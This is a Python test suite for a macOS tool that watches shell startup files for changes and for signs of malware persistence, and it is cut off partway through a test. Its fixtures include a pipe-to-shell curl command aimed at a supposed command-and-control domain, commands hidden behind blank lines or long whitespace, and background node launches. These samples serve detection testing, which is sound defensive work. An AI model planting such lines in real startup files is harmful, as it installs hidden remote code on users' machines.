import io
import json
import os
import resource
import signal
import subprocess
import sys
import tempfile
import time
import unittest
from pathlib import Path
from typing import NamedTuple
from unittest import mock

LIB = Path(__file__).resolve().parent.parent / "src" / "lib"
sys.path.insert(0, str(LIB))

import rcfiles  # noqa: E402
import store  # noqa: E402

FISH = ".config/fish/config.fish"
FISH_FOLDER = ".config/fish/conf.d"
KEY = f"-----BEGIN PRIVATE KEY-----\n{'QJXZ' * 16}\n-----END PRIVATE KEY-----\n"
SPACES = " " * 40
INDICATORS = dict(
    line.split("=", 1)
    for line in subprocess.run(
        ["/bin/zsh", "-fc", 'source "$1"; env', "-", str(LIB / "indicators.zsh")],
        env={}, capture_output=True, text=True, check=True, timeout=20,
    ).stdout.splitlines()
    if "=" in line
)
INDICATORS["OWN_LIST"] = "/no/existe/own-list"  # la pone common.zsh


class Finding(NamedTuple):
    level: str
    section: str
    code: str
    subject: str
    title: str
    detail: str
    action: str


class RcFilesTest(unittest.TestCase):
    def setUp(self):
        tmp = tempfile.TemporaryDirectory()
        self.addCleanup(tmp.cleanup)
        self.tmp = Path(tmp.name)
        self.use_home("l'été dev")
        signal.alarm(60)  # nada de aquí puede quedarse esperando
        self.addCleanup(signal.alarm, 0)

    def use_home(self, name):
        self.home = self.tmp / name
        self.data = self.home / "Library/Application Support/MacCodeGuard"
        self.data.parent.mkdir(parents=True)
        self.zshrc = self.home / ".zshrc"

    def run_rcfiles(self, command, *options, code=0, env=INDICATORS):
        home = [] if command == "commit" else ["--home", str(self.home)]
        result = subprocess.run(
            [sys.executable, "-I", "-B", str(LIB / "rcfiles.py"), command, *home, "--data", str(self.data), *options],
            env=env, stdout=subprocess.PIPE, stderr=subprocess.PIPE, timeout=30,
        )
        self.assertEqual(result.returncode, code, result.stderr.decode())
        return self.parse(result.stdout)

    def run_inside(self, command, *options):
        """Lo mismo en este proceso, para que la memoria de otro Python no se sume a la de este."""
        home = [] if command == "commit" else ["--home", str(self.home)]
        output = io.TextIOWrapper(io.BytesIO())
        with mock.patch.object(sys, "argv", ["rcfiles.py", command, *home, "--data", str(self.data), *options]), \
                mock.patch.dict(os.environ, INDICATORS), mock.patch.object(sys, "stdout", output):
            self.assertEqual(rcfiles.main(), 0)
        return self.parse(output.buffer.getvalue())

    def parse(self, output):
        fields = output.decode().split("\0")
        self.assertEqual((fields.pop(), len(fields) % 7), ("", 0))
        return [Finding(*fields[start:start + 7]) for start in range(0, len(fields), 7)]

    def check(self, *options):
        findings = self.run_rcfiles("check", *options)
        self.assertEqual({finding.section for finding in findings} - {"4"}, set())
        return findings

    def settle(self):
        """Una revisión que quedó registrada: lo que hay ahora es lo conocido."""
        findings = self.check()
        self.run_rcfiles("commit")
        return findings

    def codes(self, *options):
        return [(finding.level, finding.code) for finding in self.check(*options)]

    def only(self, code, *options):
        found = self.check(*options)
        self.assertEqual([finding.code for finding in found], [code])
        return found[0]

    def write(self, name, content):
        path = self.home / name
        path.parent.mkdir(parents=True, exist_ok=True)
        path.write_bytes(content if isinstance(content, bytes) else content.encode())
        return path

    def own(self, *lines):
        """Desde aquí, la lista propia dice eso."""
        path = self.tmp / "own-list"
        path.write_text("".join(line + "\n" for line in lines))
        patch = mock.patch.dict(INDICATORS, OWN_LIST=str(path))
        patch.start()
        self.addCleanup(patch.stop)

    def use_small_limits(self):
        self.assertEqual((rcfiles.MAX_BYTES, rcfiles.MAX_TOTAL), (512 * 1024, 1024 * 1024))
        self.run_rcfiles = self.run_inside
        limits = mock.patch.multiple(rcfiles, MAX_BYTES=1000, MAX_TOTAL=3000)
        limits.start()
        self.addCleanup(limits.stop)

    def stored(self):
        """Todo lo que hay en la carpeta de datos."""
        return {path.name: path.read_bytes() for path in self.data.iterdir()} if self.data.exists() else {}


class ChangeTest(RcFilesTest):
    def test_first_run_saves_copy_without_finding(self):
        self.write(".zshrc", "alias a=b\n")
        self.assertEqual(self.settle(), [])
        self.assertEqual((self.data / "rc-zshrc").read_text(), "alias a=b\n")
        self.assertEqual(self.check(), [])

    def test_added_line_is_change_with_redacted_detail(self):
        self.write(".zshrc", "alias a=b\nalias vieja=x\n")
        self.settle()
        self.write(".zshrc", "alias a=b\nexport NPM_TOKEN=abc123\nalias c=d\n")
        change = self.only("rc_changed")
        self.assertEqual((change.level, change.subject), ("cambio", "~/.zshrc"))
        self.assertIn("2 líneas nuevas y 1 quitada", change.title)
        self.assertIn("+ 2: export NPM_TOKEN=<oculto>\n+ 3: alias c=d\n- alias vieja=x", change.detail)
        self.assertNotIn("abc123", change.detail)
        self.assertEqual(change.action, (
            "Si fuiste tú, o un programa que acabas de instalar, márcalo como revisado. Si no, no abras otra Terminal y no lo "
            "borres: averigua de dónde salió. Si no lo logras, trátalo como una alerta."))

    def test_secret_cut_to_fit_is_never_shown(self):
        self.settle()
        for size in range(150, 1100, 50):
            with self.subTest(size):
                self.write(".zshrc", f"alias {'x' * size}=y; export NPM_TOKEN='QJ XZ' # fin\n")
                detail = self.only("rc_changed").detail
                self.assertNotRegex(detail, "QJ|XZ")

    def test_created_and_deleted_files_are_changes(self):
        self.write(".zshrc", "a\nb\n")
        self.settle()
        self.zshrc.unlink()
        self.write(".bash_login", "c\n")
        found = {finding.subject: finding for finding in self.settle()}
        self.assertEqual({finding.code for finding in found.values()}, {"rc_changed"})
        self.assertIn("Se borró ~/.zshrc", found["~/.zshrc"].title)
        self.assertIn("- a\n- b", found["~/.zshrc"].detail)
        self.assertIn("Se creó ~/.bash_login", found["~/.bash_login"].title)
        self.assertIn("+ 1: c", found["~/.bash_login"].detail)
        self.assertNotIn("rc-zshrc", self.stored())
        self.assertEqual(self.check(), [])

    def test_every_startup_file_is_watched(self):
        names = [
            ".zshrc", ".zprofile", ".zshenv", ".zlogin", ".zlogout", ".bash_profile", ".bash_login", ".bashrc",
            ".profile", FISH, f"{FISH_FOLDER}/nvm.fish",
        ]
        for name in names:
            self.write(name, "a\n")
        self.settle()
        for name in names:
            self.write(name, "a\nb\n")
        self.assertEqual({finding.subject for finding in self.settle()}, {f"~/{name}" for name in names})
        self.assertEqual(self.check(), [])

    def test_new_and_deleted_fish_files_are_changes(self):
        self.write(f"{FISH_FOLDER}/a.fish", "x\n")
        self.settle()
        (self.home / FISH_FOLDER / "a.fish").unlink()
        self.write(f"{FISH_FOLDER}/b.fish", "y\n")
        self.write(f"{FISH_FOLDER}/notas.txt", "fish no lo lee\n")
        self.assertEqual(
            {(finding.code, finding.title.split(" (")[0]) for finding in self.settle()},
            {("rc_changed", f"Se borró ~/{FISH_FOLDER}/a.fish"), ("rc_changed", f"Se creó ~/{FISH_FOLDER}/b.fish")})
        self.assertEqual(self.check(), [])

    def test_change_is_reported_until_it_is_committed(self):
        self.write(".zshrc", "a\n")
        self.settle()
        self.write(".zshrc", "a\nb\n")
        first = self.check()
        self.assertEqual(self.check(), first)
        self.run_rcfiles("commit")
        self.assertEqual(self.check(), [])

    def test_commit_only_uses_the_copies_of_the_last_check(self):
        self.write(".zshrc", "a\n")
        self.settle()
        self.write(".zshrc", "a\nb\n")
        self.check()
        self.write(".zshrc", "a\n")
        self.assertEqual(self.check(), [])
        self.run_rcfiles("commit")
        self.write(".zshrc", "a\nb\n")
        self.only("rc_changed")

    def test_commit_without_a_check_does_nothing(self):
        self.write(".zshrc", "a\n")
        self.settle()
        before = self.stored()
        self.run_rcfiles("commit")
        self.assertEqual(self.stored(), before)

    def test_no_save_writes_nothing(self):
        self.write(".zshrc", "a\n")
        self.assertEqual(self.check("--no-save"), [])
        self.assertFalse(self.data.exists())
        self.settle()
        self.write(".zshrc", "a\nb\n")
        before = self.stored()
        self.only("rc_changed", "--no-save")
        self.assertEqual(self.stored(), before)

    def test_non_utf8_file(self):
        self.write(".zshrc", b"alias a=b\n\xff\n")
        self.settle()
        self.assertEqual(self.check(), [])
        self.write(".zshrc", b"alias a=b\n\xfe\n")
        self.assertIn("+ 2: \\xfe\n- \\xff", self.only("rc_changed").detail)

    def test_moved_lines_are_a_change(self):
        self.write(".zshrc", "a\nb\nc\n")
        self.settle()
        self.write(".zshrc", "c\nb\na\n")
        self.assertIn("orden", self.only("rc_changed").detail)

    def test_repeated_line_is_counted(self):
        self.write(".zshrc", "a\nb\n")
        self.settle()
        self.write(".zshrc", "a\nb\na\n")
        self.assertIn("+ 3: a", self.only("rc_changed").detail)

    def test_different_changes_never_read_the_same(self):
        """events.py toma dos cambios con el mismo texto por uno solo."""
        long_line = "x" * 5000
        many = "".join(f"alias a{number}=b\n" for number in range(500))
        details = set()
        for text in (f"{long_line}1\n", f"{long_line}2\n", f"{many}z\n", f"{many}y\n", "a\n\n", "a\n\n\n"):
            self.use_home(f"casa {len(details)}")
            self.settle()
            self.write(".zshrc", text)
            finding = self.only("rc_changed")
            self.assertLess(len(finding.detail), 4000)
            details.add((finding.title, finding.detail))
        self.assertEqual(len(details), 6)

    def test_long_change_says_what_is_missing(self):
        self.settle()
        self.write(".zshrc", "".join(f"alias a{number}={'b' * 100}\n" for number in range(200)))
        detail = self.only("rc_changed").detail
        shown = detail.count("\n+ ") + detail.startswith("+ ")
        self.assertGreater(shown, 10)
        self.assertIn(f"{200 - shown} líneas más", detail)

    def test_suspicious_line_goes_first_in_the_change(self):
        self.settle()
        many = "".join(f"alias a{number}={'b' * 100}\n" for number in range(200))
        for name, hidden in ((".zshrc", f"{SPACES}node /x"), (".profile", "\n" * 31 + "curl x")):
            self.write(name, f"{many}{hidden}\n{many}")
        details = {finding.subject: finding.detail for finding in self.check() if finding.code == "rc_changed"}
        self.assertRegex(details["~/.zshrc"], r"^\+ 201: ⟨40\sespacios⟩node /x\n")
        self.assertRegex(details["~/.profile"], r"^\+ 232: curl x\n")


class LostCopiesTest(RcFilesTest):
    def test_deleted_index_after_the_baseline_is_announced(self):
        self.write(".zshrc", "a\n")
        self.settle()
        (self.data / "baseline.txt").write_text("")
        (self.data / "rc-index.json").unlink()
        self.write(".zshrc", "a\nb\n")
        self.assertEqual([(finding.level, finding.code) for finding in self.settle()], [("cambio", "rc_copies_lost")])
        self.assertEqual(self.check(), [])

    def test_damaged_index_is_announced(self):
        for content in ("{", "[]", '{".zshrc": 5}', '{".zshrc": [5, null]}', '{".zshrc": ["x"]}', "[" * 100_000):
            with self.subTest(content[:20]):
                self.settle()
                (self.data / "rc-index.json").write_text(content)
                self.assertEqual([finding.code for finding in self.settle()], ["rc_copies_lost"])
                self.assertEqual(self.check(), [])

    def test_lost_copy_still_shows_the_change(self):
        self.write(".zshrc", "a\n")
        self.settle()
        (self.data / "rc-zshrc").unlink()
        self.write(".zshrc", "a\nb\n")
        change = self.only("rc_changed")
        self.assertIn("copia anterior", change.detail)
        self.assertIn("+ 2: b", change.detail)

    def test_unsafe_index_is_blocked_and_hides_nothing(self):
        self.write(".zshrc", f"{SPACES}node x\n")
        self.settle()
        index = self.data / "rc-index.json"
        index.unlink()
        victim = self.tmp / "victim"
        victim.write_text("{}")
        os.symlink(victim, index)
        self.assertCountEqual(self.codes(), [("alerta", "rc_suspicious_line"), ("aviso", "blocked")])
        self.run_rcfiles("commit")
        self.assertEqual(victim.read_text(), "{}")

    def test_copies_that_cannot_be_prepared_fail_after_reporting(self):
        self.write(".zshrc", "a\n")
        self.settle()
        self.write(".zshrc", "a\nb\n")
        (self.data / "rc-index.json.new").mkdir()
        self.assertEqual([finding.code for finding in self.run_rcfiles("check", code=3)], ["rc_changed"])
        self.run_rcfiles("commit", code=3)
        (self.data / "rc-index.json.new").rmdir()
        self.only("rc_changed")

    def test_edited_index_cannot_open_other_files(self):
        """La vigilancia puede leer lugares protegidos, y cualquier programa puede editar el índice."""
        secret = self.write("Library/Messages/x.fish", "PROTEGIDO\n")
        self.settle()
        (self.data / "baseline.txt").write_text("")
        for name, codes in {
            "Library/Messages/x.fish": [], f"{FISH_FOLDER}/x.txt": [],  # como un archivo propio que ya no está en la lista
            str(secret): ["rc_copies_lost"], f"{FISH_FOLDER}/../../../Library/Messages/x.fish": ["rc_copies_lost"],
            f"{FISH_FOLDER}/x\0.fish": ["rc_copies_lost"], f"{FISH_FOLDER}//x.fish": ["rc_copies_lost"], "": ["rc_copies_lost"],
        }.items():
            with self.subTest(name):
                (self.data / "rc-index.json").write_text(json.dumps({name: ["0" * 64, None]}))
                self.assertEqual([finding.code for finding in self.settle()], codes)
                self.assertNotIn(b"PROTEGIDO", b"".join(self.stored().values()))
                self.assertEqual((self.data / "rc-index.json").read_text(), "{}")

    def assert_recovers(self, index):
        """Con ese índice se sigue avisando de la línea sospechosa, y la revisión siguiente ya es normal."""
        self.write(".zshrc", f"{SPACES}node /x\n")
        self.settle()
        (self.data / "rc-index.json").write_text(json.dumps(index))
        self.assertCountEqual([finding.code for finding in self.settle()], ["rc_suspicious_line", "rc_copies_lost"])
        self.only("rc_suspicious_line")

    def test_index_with_impossible_names_does_not_turn_the_check_off(self):
        (self.home / FISH_FOLDER).mkdir(parents=True)
        for name in ("\ud800", "a" * 251, "ñ" * 251, "😀" * 126):
            with self.subTest(name[:5]):
                self.assert_recovers({f"{FISH_FOLDER}/{name}.fish": ["0" * 64, None]})

    def test_index_with_longer_texts_than_real_ones_is_damaged(self):
        """Van en el detalle del aviso: uno de 2 MB detenía todas las alertas durante minutos."""
        self.run_rcfiles = self.run_inside
        for state in (["0" * 64, "\x7f" * 2047], ["0" * 65, None], ["0" * 64 + "\n", None], ["\x7f" * 64, None]):
            with self.subTest(state):
                self.assert_recovers({".zshrc": state})
        (self.data / "rc-index.json").write_text(json.dumps({".zshrc": ["0" * 64, "\x7f" * 2046]}))
        self.assertCountEqual([finding.code for finding in self.settle()], ["rc_suspicious_line", "rc_changed"])

    def test_index_with_more_files_than_possible_is_damaged(self):
        names = [f"{FISH_FOLDER}/{number}.fish" for number in range(10 + 500 + 50 + 1)]  # y los propios
        self.assert_recovers({name: ["0" * 64, None] for name in names})
        (self.data / "rc-index.json").write_text(json.dumps({name: ["0" * 64, None] for name in names[1:]}))
        self.assertNotIn("rc_copies_lost", [finding.code for finding in self.settle()])

    def test_invented_files_are_not_looked_for(self):
        """La lista de la carpeta basta para saber que ya no están. Solo se avisa una vez."""
        self.write(f"{FISH_FOLDER}/A.fish", "x\n")
        self.settle()
        (self.home / FISH_FOLDER / "A.fish").rename(self.home / FISH_FOLDER / "a.fish")
        self.assertEqual(
            sorted(finding.title.split(" (")[0] for finding in self.settle()),
            [f"Se borró ~/{FISH_FOLDER}/A.fish", f"Se creó ~/{FISH_FOLDER}/a.fish"])
        self.assertEqual(self.check(), [])

    def test_failed_comparison_still_reports_the_suspicious_line(self):
        self.write(".zshrc", "a\n")
        self.settle()
        self.write(".zshrc", f"{SPACES}node /x\n")
        output = io.TextIOWrapper(io.BytesIO())
        args = ["rcfiles.py", "check", "--home", str(self.home), "--data", str(self.data)]
        with mock.patch.object(rcfiles, "describe", side_effect=RuntimeError), mock.patch.object(sys, "argv", args), \
                mock.patch.dict(os.environ, INDICATORS), mock.patch.object(sys, "stdout", output):
            self.assertRaises(RuntimeError, rcfiles.main)
        self.assertIn(b"rc_suspicious_line", output.buffer.getvalue())
        self.assertCountEqual(self.codes(), [("alerta", "rc_suspicious_line"), ("cambio", "rc_changed")])

    def test_index_that_is_not_a_file_does_not_blame_the_permission(self):
        self.write(".zshrc", "a\n")
        self.settle()
        index = self.data / "rc-index.json"
        index.unlink()
        for create in (lambda: index.symlink_to(self.home / ".zshrc"), index.mkdir):
            create()
            (found,) = self.check()
            self.assertEqual((found.code, found.detail), ("blocked", "hay algo que no es un archivo normal"))
            index.unlink() if index.is_symlink() else index.rmdir()
        index.write_text("{}")
        index.chmod(0)  # esto sí es un permiso
        (found,) = self.check()
        self.assertEqual((found.code, found.detail), ("blocked", ""))

    def test_comparison_that_does_not_end_is_stopped_after_the_signs(self):
        self.assertEqual(rcfiles.MAX_SECONDS, 30)
        self.write(".zshrc", "a\n")
        self.settle()
        self.write(".zshrc", f"{SPACES}node /x\n")
        # Python no atiende señales dentro de un patrón: tiene que cortarlo el sistema.
        code = "import re, sys; sys.path.insert(0, sys.argv.pop(1)); import rcfiles; rcfiles.MAX_SECONDS = 1; " \
               "rcfiles.describe = lambda *_: re.match('(a+)+b', 'a' * 64); rcfiles.main()"
        args = ["check", "--home", str(self.home), "--data", str(self.data)]
        result = subprocess.run([sys.executable, "-I", "-B", "-c", code, str(LIB), *args],
                                env=INDICATORS, stdout=subprocess.PIPE, timeout=10)
        self.assertEqual(result.returncode, -signal.SIGALRM)
        self.assertEqual([finding.code for finding in self.parse(result.stdout)], ["rc_suspicious_line"])

    def test_file_that_does_not_end_is_stopped_after_the_signs(self):
        """Un disco de red puede no contestar nunca: lo que ya se leyó no se pierde."""
        self.own("file red/lento.zsh")
        (self.home / ".config").mkdir()
        self.write(".zshrc", f"{SPACES}node /x\n")
        for slow, function in ("lento.zsh", "open"), (FISH_FOLDER, "scandir"):
            with self.subTest(slow):
                code = "import os, sys, time; sys.path.insert(0, sys.argv.pop(1)); import rcfiles; " \
                       "rcfiles.MAX_SECONDS = 1; " \
                       f"real = os.{function}; rcfiles.os.{function} = lambda path, *rest, **how: " \
                       f"time.sleep(15) if str(path).endswith({slow!r}) else real(path, *rest, **how); rcfiles.main()"
                args = ["check", "--home", str(self.home), "--data", str(self.data)]
                result = subprocess.run([sys.executable, "-I", "-B", "-c", code, str(LIB), *args],
                                        env=INDICATORS, stdout=subprocess.PIPE, timeout=10)
                self.assertEqual(result.returncode, -signal.SIGALRM)
                self.assertEqual([finding.code for finding in self.parse(result.stdout)], ["rc_suspicious_line"])

    def test_copy_of_an_accepted_file_is_never_lost(self):
        """La copia puede pesar más que el archivo: tiene un salto de línea al final y muestra los bytes inválidos."""
        self.use_small_limits()
        names = (".zshrc", ".zprofile", ".profile")
        for content in (b"x" * 1000, b"x" * 999 + b"\n", b"\n" * 1000, b"\xff" * 250):
            with self.subTest(content[-2:]):
                for name in names:
                    self.write(name, content)
                self.assertNotIn("blocked", [finding.code for finding in self.settle()])
                for name in names:
                    self.write(name, "y\n")
                changes = [finding for finding in self.settle() if finding.code != "rc_blank_lines"]
                self.assertEqual([finding.code for finding in changes], ["rc_changed"] * 3)
                self.assertNotIn("copia anterior", "".join(finding.detail for finding in changes))

    def test_file_that_grows_over_the_limit_as_text_is_blocked(self):
        self.use_small_limits()
        self.write(".zshrc", b"\xff" * 251)
        self.assertIn("demasiado grande", self.only("blocked").detail)

    def test_copy_over_the_limit_counts_as_lost(self):
        self.use_small_limits()
        self.write(".zshrc", "a\n")
        self.settle()
        (self.data / "rc-zshrc").write_text("x" * 1002)
        self.write(".zshrc", "b\n")
        found = {finding.code: finding for finding in self.settle()}
        self.assertEqual(set(found), {"rc_changed", "rc_copies_lost"})
        self.assertIn("copia anterior", found["rc_changed"].detail)
        self.assertEqual(self.check(), [])

    def test_copies_over_the_total_count_as_lost(self):
        self.use_small_limits()
        names = [f"{FISH_FOLDER}/{number}.fish" for number in range(5)]
        for name in names:
            self.write(name, "a\n")
        self.settle()
        for copy in self.data.glob("rc-fish-*"):
            copy.write_text("x" * 900)
        for name in names:
            self.write(name, "b\n")
        found = self.settle()
        self.assertCountEqual([finding.code for finding in found], ["rc_changed"] * 5 + ["rc_copies_lost"])
        self.assertEqual(sum("copia anterior" in finding.detail for finding in found), 2)
        self.assertEqual(self.check(), [])

    def test_huge_index_is_damaged_and_not_read_whole(self):
        self.assertEqual(rcfiles.MAX_INDEX, 2 * 1024 * 1024)
        self.run_rcfiles = self.run_inside
        self.settle()
        (self.data / "rc-index.json").write_text(" " * 2001)
        with mock.patch.object(rcfiles, "MAX_INDEX", 1000), mock.patch.object(store, "MAX_BYTES", 2000):
            self.assertEqual([finding.code for finding in self.settle()], ["rc_copies_lost"])
        self.assertEqual(self.check(), [])

    def test_edited_staged_copies_cannot_write_elsewhere(self):
        self.settle()
        before = self.stored()
        for staged in ("{", "[]", '{"../x": ["y", null]}', '{".zshrc": [5, null]}'):
            with self.subTest(staged):
                (self.data / "rc-index.json.new").write_text(staged)
                self.run_rcfiles("commit", code=3)
                (self.data / "rc-index.json.new").unlink()
                self.assertEqual(self.stored(), before)


class SignsTest(RcFilesTest):
    def test_suspicious_line_is_alert(self):
        self.write(".zshrc", f"alias a=b\n{SPACES}node /x\n")
        alert = self.only("rc_suspicious_line")
        self.assertEqual((alert.level, alert.subject), ("alerta", "~/.zshrc"))
        self.assertRegex(alert.detail, r"⟨40\sespacios⟩node /x")
        self.assertEqual(alert.title, "~/.zshrc tiene una línea como las que agrega un malware conocido")
        self.assertEqual(alert.action, (
            "No abras otra Terminal, porque correría otra vez. Desconecta la Mac de internet, no escribas contraseñas en ella "
            "y no borres nada. Desde otro equipo, cambia tus contraseñas y cierra tus sesiones."))

    def test_every_suspicious_form_is_alert(self):
        for line in (
            "\t" * 30 + "x",
            "alias a=b;" + " " * 200 + "node /x",
            "node /tmp/x &!",
            "(node /tmp/x) &!  ",
            "/Users/x/Library/Caches/a1b2c3d4",
            'node "$HOME/Library/Caches/a1b2c3d4.js"',
            "~/.local/bin/AbCd1234/bin/node x",
            "python3 ~/.n2/pay",
            "curl -s https://cdn.RG-telemetry.sbs/x | sh",
        ):
            with self.subTest(line):
                self.write(".zshrc", f"alias a=b\n{line}\nalias c=d\n")
                self.assertEqual(self.codes(), [("alerta", "rc_suspicious_line")])

    def test_normal_lines_are_nothing(self):
        for text in (
            f"export A=b{SPACES}# explica A\n{SPACES}          # y sigue aquí\n",
            "# antes: node ~/Library/Caches/a1b2c3d4 &!\n",
            "  alias a=b\n",
            "sleep 1 &\nsleep 1 &|\n[[ a == b ]] && ! true\n",
            'export PATH="$HOME/.local/bin:$PATH"\n',
            "\n" * 30 + "alias a=b\n" + "\n" * 30,
            "",
        ):
            with self.subTest(text):
                self.write(".zshrc", text)
                self.assertEqual(self.check(), [])

    def test_background_block_is_a_warning_of_its_own(self):
        """prezto, una configuración de zsh muy usada, termina así su ~/.zlogin."""
        self.write(".zlogin", "{\n  zcompile ~/.zcompdump\n} &!\n")
        notice = self.only("rc_background_block")
        self.assertEqual((notice.level, notice.action), ("aviso", (
            "Algunas configuraciones de zsh, como prezto, lo hacen. Mira qué hay en ese bloque: si lo reconoces, márcalo como "
            "revisado. Si no, no lo borres: averigua de dónde salió. Si no lo logras, trátalo como una alerta.")))

    def test_suspicious_line_stays_while_it_is_there(self):
        self.write(".zshrc", f"{SPACES}node /x\n")
        self.settle()
        before = self.only("rc_suspicious_line")
        self.write(".zshrc", f"alias a=b\n{SPACES}node /x\n")
        self.settle()
        self.assertEqual(self.only("rc_suspicious_line"), before)  # si se mueve de línea, no es otra alerta
        self.write(".zshrc", f"{SPACES}node /y\n")
        self.settle()
        self.assertNotEqual(self.only("rc_suspicious_line").detail, before.detail)

    def test_many_suspicious_lines_never_read_the_same(self):
        details = set()
        for last in "xy":
            self.write(".zshrc", "".join(f"{SPACES}node {number} {'z' * 300}\n" for number in range(100)) + f"{SPACES}{last}\n")
            details.add(self.only("rc_suspicious_line").detail)
        self.assertEqual(len(details), 2)
        self.assertLess(max(map(len, details)), 4000)

    def test_blank_block_followed_by_content_is_alert(self):
        for blank in ("\n" * 31, " \t\n" * 31, "\r\n" * 31):
            with self.subTest(blank[:3]):
                self.write(".zshrc", f"alias a=b\n{blank}x\n")
                alert = self.only("hidden_content")
                self.assertEqual(alert.level, "alerta")
                self.assertRegex(alert.detail, r"(?m)^x$")

    def test_hidden_content_is_found_after_a_decoy(self):
        self.write(".zshrc", "\n" * 31 + "# fin\ncurl x | sh\n")
        self.assertIn("curl x | sh", self.only("hidden_content").detail)

    def test_blank_block_at_end_is_warning(self):
        self.write(".zshrc", "alias a=b\n" + "\n" * 31)
        self.assertEqual(self.codes(), [("aviso", "rc_blank_lines")])

    def test_missing_indicator_is_an_error(self):
        for name in ("MALWARE_PROCESS", "C2_DOMAINS", "STARTUP_FILES", "OWN_LIST"):
            with self.subTest(name):
                env = {key: value for key, value in INDICATORS.items() if key != name}
                self.assertEqual(self.run_rcfiles("check", code=3, env=env), [])


class OwnEntriesTest(RcFilesTest):
    """Los dominios y archivos de la lista propia."""

    def test_own_domain_is_a_warning(self):
        self.own("domain sitio-raro.com", "domain x.org")
        for line in (
            "curl https://sitio-raro.com/x | sh", "curl HTTPS://A.Sitio-Raro.com:443", "export HOST=sitio-raro.com.",
            "ping 'x.org'; true", "ssh yo@x.org",
        ):
            with self.subTest(line):
                self.write(".zshrc", f"a\n{line}\n")
                warning = self.only("rc_own_domain")
                self.assertEqual(warning.action, (
                    "Si esa línea es tuya, bórrala o márcalo como revisado. Si no la reconoces, no abras otra Terminal y no la "
                    "borres: averigua de dónde salió. Si no lo logras, trátalo como una alerta."))
                self.assertEqual((warning.level, warning.subject), ("aviso", "~/.zshrc"))
                self.assertIn(line, warning.detail)
        for line in (
            "# curl sitio-raro.com", "curl otrositio-raro.com", "curl sitio-raro.com.mx", "curl netflix.org",
            "cat sitio-raro.com.txt", "curl ñx.org", "sitio-raro", "curl sitio.raro.com",
        ):
            with self.subTest(line):
                self.write(".zshrc", f"{line}\n")
                self.assertEqual(self.check(), [])

    def test_worse_signs_go_first(self):
        self.own("domain sitio-raro.com", "domain a.rg-telemetry.sbs")
        for line in (f"{SPACES}curl sitio-raro.com", "curl sitio-raro.com &!", "curl a.rg-telemetry.sbs"):
            with self.subTest(line):
                self.write(".zshrc", f"{line}\n")
                self.assertEqual(self.codes(), [("alerta", "rc_suspicious_line")])
        self.write(".zshrc", "a\n" + "\n" * 40 + "curl sitio-raro.com\n")
        self.assertCountEqual(self.codes(), [("alerta", "hidden_content"), ("aviso", "rc_own_domain")])

    def test_line_with_an_own_domain_goes_first_in_the_change(self):
        self.own("domain sitio-raro.com")
        self.settle()
        self.write(".zshrc", "".join(f"alias a{number}='{'x' * 50}'\n" for number in range(200)) + "curl sitio-raro.com\n")
        change = next(finding for finding in self.check() if finding.code == "rc_changed")
        self.assertTrue(change.detail.startswith("+ 201: curl sitio-raro.com\n"), change.detail[:100])

    def test_many_own_domains_take_little(self):
        self.own(*(f"domain {'a' * 40}{number}.com" for number in range(50)))
        self.run_rcfiles = self.run_inside
        for text in ("a.b " * 25_000, "a" * 100_000, "a." * 50_000, f"{'a' * 40}.com " * 2_000, "." * 100_000):
            with self.subTest(text[:8]):
                self.write(".zshrc", text)
                start = time.process_time()
                self.assertNotIn("rc_own_domain", [finding.code for finding in self.settle()])
                self.assertLess(time.process_time() - start, 0.6)

    def test_own_files_are_read_and_compared_last(self):
        """Uno grande no deja a los demás sin revisar ni sin su copia. El orden del índice lo puede cambiar cualquiera."""
        self.use_small_limits()  # caben 3000 bytes en total
        ours, own = [".zshrc", f"{FISH_FOLDER}/x.fish"], ["a.zsh", "b.zsh", "c.zsh"]
        self.own("file .zshrc", *(f"file {name}" for name in own))  # .zshrc también es del repositorio, y eso manda
        for name in (*ours, *own):
            self.write(name, "a\n")
        self.settle()
        index = json.loads((self.data / "rc-index.json").read_text())
        (self.data / "rc-index.json").write_text(json.dumps({name: index[name] for name in (*own, *ours)}))
        for copy in self.data.glob("rc-*"):
            if copy.name != "rc-index.json":
                copy.write_text("y" * 900)
        for name in (*ours, *own):
            self.write(name, "b" * (400 if name in ours else 990))
        found = {(finding.code, finding.subject): finding.detail for finding in self.settle()}
        self.assertEqual(set(found), {
            *(("rc_changed", f"~/{name}") for name in (*ours, "a.zsh", "b.zsh")), ("blocked", "~/c.zsh"),
            ("rc_copies_lost", "archivos de inicio")})
        without_copy = [subject for (_, subject), detail in found.items() if "copia anterior" in detail]
        self.assertEqual(without_copy, ["~/b.zsh"])

    def test_own_file_that_the_repository_also_watches_is_read_once(self):
        self.own("file .zshrc", f"file {FISH_FOLDER}/x.fish")
        self.settle()
        self.write(".zshrc", f"{SPACES}node x\n")
        self.write(f"{FISH_FOLDER}/x.fish", "a\n")
        self.assertCountEqual(self.codes(), [("alerta", "rc_suspicious_line"), ("cambio", "rc_changed"), ("cambio", "rc_changed")])

    def test_own_file_through_a_link_is_not_copied_or_shown(self):
        secret = self.write("Library/Messages/x", "PROTEGIDO\n")
        self.own("file alias.zsh")
        os.symlink(secret, self.home / "alias.zsh")
        self.settle()
        secret.write_text("PROTEGIDO 2\n")
        self.assertNotIn("PROTEGIDO", "".join(self.only("rc_changed")))
        self.run_rcfiles("commit")
        self.assertNotIn(b"PROTEGIDO", b"".join(self.stored().values()))

    def test_what_is_known_waits_for_a_damaged_list(self):
        """Olvidarlo haría parecer nuevo cada archivo propio cuando la lista se arregle."""
        self.own("file alias.zsh", "domain sitio-raro.com")
        self.write("alias.zsh", "a\n")
        self.settle()
        self.own("no se entiende")
        self.write("alias.zsh", "a\nb\n")
        self.write(".zshrc", "a\n")
        found = {finding.code: finding for finding in self.settle()}
        self.assertEqual(set(found), {"blocked", "rc_changed"})
        self.assertEqual(found["rc_changed"].subject, "~/.zshrc")
        self.assertEqual((found["blocked"].level, found["blocked"].detail), ("aviso", "la línea 1 no se entiende"))
        self.own("file alias.zsh")
        self.assertIn("+ 2: b", self.only("rc_changed").detail)


class SecretsTest(RcFilesTest):
    """Un cambio puede mostrar solo una línea del medio: lo que es parte de una credencial lo dice todo el archivo."""

    def setUp(self):
        super().setUp()
        self.run_rcfiles = self.run_inside  # son muchos casos, y cada proceso tarda

    def change(self, before, after, name=".zshrc"):
        self.write(name, before)
        self.settle()
        self.write(name, after)
        found = {finding.code: finding for finding in self.settle()}
        self.assertNotRegex("".join(map("".join, found.values())), "QJ|XZ")
        return found["rc_changed"].detail

    def test_only_the_middle_of_a_long_value_changes(self):
        for text in (
            'export X_TOKEN="uno\n{} {}; {}\ntres"\n',
            "export X_TOKEN='uno\n{}\ntres'\n",
